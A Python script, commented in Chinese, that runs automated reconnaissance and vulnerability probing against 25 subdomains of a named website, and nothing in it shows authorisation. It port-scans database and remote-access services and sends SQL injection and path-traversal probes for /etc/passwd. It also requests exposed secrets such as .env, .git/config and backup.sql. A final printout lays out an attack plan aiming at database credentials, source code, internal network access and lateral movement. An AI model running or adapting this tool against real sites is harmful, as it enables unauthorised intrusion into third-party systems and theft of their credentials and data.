# -*- coding: utf-8 -*-
"""
子域名深度测试
发现了25个子域名，逐个测试
"""

import requests
import socket
from concurrent.futures import ThreadPoolExecutor

# 发现的子域名
subdomains = [
    ('www.51cg1.com', '198.18.0.20'),
    ('mail.51cg1.com', '198.18.0.26'),
    ('ftp.51cg1.com', '198.18.0.27'),
    ('admin.51cg1.com', '198.18.0.22'),
    ('test.51cg1.com', '198.18.0.23'),
    ('dev.51cg1.com', '198.18.0.24'),
    ('staging.51cg1.com', '198.18.0.12'),
    ('api.51cg1.com', '198.18.0.25'),
    ('blog.51cg1.com', '198.18.0.21'),
    ('shop.51cg1.com', '198.18.0.13'),
    ('forum.51cg1.com', '198.18.0.14'),
    ('bbs.51cg1.com', '198.18.0.15'),
    ('wiki.51cg1.com', '198.18.0.16'),
    ('docs.51cg1.com', '198.18.0.17'),
    ('cdn.51cg1.com', '198.18.0.18'),
    ('static.51cg1.com', '198.18.0.19'),
    ('img.51cg1.com', '198.18.0.20'),
    ('image.51cg1.com', '198.18.0.21'),
    ('upload.51cg1.com', '198.18.0.22'),
    ('file.51cg1.com', '198.18.0.23'),
    ('db.51cg1.com', '198.18.0.24'),
    ('mysql.51cg1.com', '198.18.0.25'),
    ('redis.51cg1.com', '198.18.0.26'),
    ('mongo.51cg1.com', '198.18.0.27'),
    ('vpn.51cg1.com', '198.18.0.28'),
    ('remote.51cg1.com', '198.18.0.29'),
]

print("="*80)
print("🔍 SUBDOMAIN DEEP TESTING")
print("="*80)
print(f"Found {len(subdomains)} subdomains")
print()

def test_subdomain(hostname, ip):
    """深度测试单个子域名"""
    result = {
        'hostname': hostname,
        'ip': ip,
        'http': None,
        'https': None,
        'ports': [],
        'services': [],
        'vulnerabilities': []
    }
    
    print(f"\n{'='*80}")
    print(f"Testing: {hostname} ({ip})")
    print(f"{'='*80}")
    
    # 1. HTTP测试
    try:
        response = requests.get(f"http://{hostname}", timeout=5, allow_redirects=True)
        result['http'] = response.status_code
        print(f"✅ HTTP: {response.status_code}")
        print(f"   Final URL: {response.url}")
        print(f"   Server: {response.headers.get('Server', 'Unknown')}")
        print(f"   Content-Length: {len(response.content)}")
        
        # 检查是否有登录页面
        if any(keyword in response.text.lower() for keyword in ['login', 'password', 'username', '登录']):
            print(f"   🔥 LOGIN PAGE DETECTED!")
            result['vulnerabilities'].append('login_page')
        
        # 检查是否有目录列表
        if 'Index of' in response.text or 'Directory listing' in response.text:
            print(f"   🔥 DIRECTORY LISTING ENABLED!")
            result['vulnerabilities'].append('directory_listing')
        
        # 检查是否有敏感信息
        if any(keyword in response.text.lower() for keyword in ['password', 'database', 'mysql', 'root', 'admin']):
            print(f"   ⚠️ May contain sensitive information")
            result['vulnerabilities'].append('sensitive_info')
    
    except requests.exceptions.ConnectionError:
        print(f"❌ HTTP: Connection refused")
    except requests.exceptions.Timeout:
        print(f"❌ HTTP: Timeout")
    except Exception as e:
        print(f"❌ HTTP: {e}")
    
    # 2. HTTPS测试
    try:
        response = requests.get(f"https://{hostname}", timeout=5, verify=False, allow_redirects=True)
        result['https'] = response.status_code
        print(f"✅ HTTPS: {response.status_code}")
        print(f"   Server: {response.headers.get('Server', 'Unknown')}")
    except:
        print(f"❌ HTTPS: Not available")
    
    # 3. 端口扫描
    print(f"\n[Port Scanning]")
    common_ports = [21, 22, 23, 25, 80, 443, 3306, 3389, 5432, 6379, 8080, 8443, 27017]
    
    for port in common_ports:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result_code = sock.connect_ex((ip, port))
            sock.close()
            
            if result_code == 0:
                print(f"   ✅ Port {port} OPEN")
                result['ports'].append(port)
        except:
            pass
    
    # 4. 测试常见漏洞
    print(f"\n[Vulnerability Testing]")
    
    # SQL注入
    try:
        sqli_url = f"http://{hostname}/index.php?id=1'"
        response = requests.get(sqli_url, timeout=3)
        if any(err in response.text.lower() for err in ['sql', 'mysql', 'syntax']):
            print(f"   🔥 POSSIBLE SQL INJECTION!")
            result['vulnerabilities'].append('sqli')
    except:
        pass
    
    # 文件包含
    try:
        lfi_url = f"http://{hostname}/index.php?file=../../../etc/passwd"
        response = requests.get(lfi_url, timeout=3)
        if 'root:' in response.text:
            print(f"   🔥 LFI VULNERABILITY FOUND!")
            result['vulnerabilities'].append('lfi')
    except:
        pass
    
    # 敏感文件
    sensitive_files = ['/.git/config', '/.env', '/config.php', '/phpinfo.php', '/backup.sql']
    for file in sensitive_files:
        try:
            response = requests.get(f"http://{hostname}{file}", timeout=3)
            if response.status_code == 200 and len(response.content) > 0:
                print(f"   🔥 SENSITIVE FILE: {file}")
                result['vulnerabilities'].append(f'sensitive_file:{file}')
        except:
            pass
    
    return result

# 并发测试所有子域名
print("Starting concurrent subdomain testing...")
print()

results = []
with ThreadPoolExecutor(max_workers=5) as executor:
    futures = [executor.submit(test_subdomain, hostname, ip) for hostname, ip in subdomains]
    
    for future in futures:
        try:
            result = future.result()
            results.append(result)
        except Exception as e:
            print(f"Error: {e}")

# 总结
print("\n" + "="*80)
print("📊 SUBDOMAIN TESTING SUMMARY")
print("="*80)

print(f"\nTotal subdomains tested: {len(results)}")

# HTTP可访问的
http_accessible = [r for r in results if r['http'] and r['http'] != 502]
print(f"\nHTTP accessible: {len(http_accessible)}")
for r in http_accessible:
    print(f"  - {r['hostname']}: HTTP {r['http']}")

# HTTPS可访问的
https_accessible = [r for r in results if r['https']]
print(f"\nHTTPS accessible: {len(https_accessible)}")
for r in https_accessible:
    print(f"  - {r['hostname']}: HTTPS {r['https']}")

# 有开放端口的
with_ports = [r for r in results if r['ports']]
print(f"\nSubdomains with open ports: {len(with_ports)}")
for r in with_ports:
    print(f"  - {r['hostname']} ({r['ip']}): {r['ports']}")

# 有漏洞的
with_vulns = [r for r in results if r['vulnerabilities']]
print(f"\n🔥 Subdomains with vulnerabilities: {len(with_vulns)}")
for r in with_vulns:
    print(f"  - {r['hostname']}: {r['vulnerabilities']}")

# 保存结果
with open("subdomain_test_results.txt", "w", encoding="utf-8") as f:
    f.write("SUBDOMAIN TESTING RESULTS\n")
    f.write("="*80 + "\n\n")
    
    for r in results:
        f.write(f"Hostname: {r['hostname']}\n")
        f.write(f"IP: {r['ip']}\n")
        f.write(f"HTTP: {r['http']}\n")
        f.write(f"HTTPS: {r['https']}\n")
        f.write(f"Open Ports: {r['ports']}\n")
        f.write(f"Vulnerabilities: {r['vulnerabilities']}\n")
        f.write("-"*80 + "\n\n")

print(f"\n✅ Results saved to subdomain_test_results.txt")

print("\n" + "="*80)
print("🎯 NEXT STEPS")
print("="*80)
print("""
发现了25个子域名！这是重大发现！

优先测试：
1. admin.51cg1.com - 可能是管理后台
2. test.51cg1.com - 测试环境可能防护较弱
3. dev.51cg1.com - 开发环境可能有漏洞
4. staging.51cg1.com - 预发布环境
5. api.51cg1.com - API接口
6. upload.51cg1.com - 文件上传功能

攻击策略：
1. 测试环境通常防护较弱
2. 开发环境可能有调试信息
3. API可能有认证绕过
4. 上传功能可能有文件上传漏洞

如果任何一个子域名被攻破，可能获取：
- 数据库凭证
- 源代码
- 内网访问权限
- 横向移动到主站
""")
print("="*80)
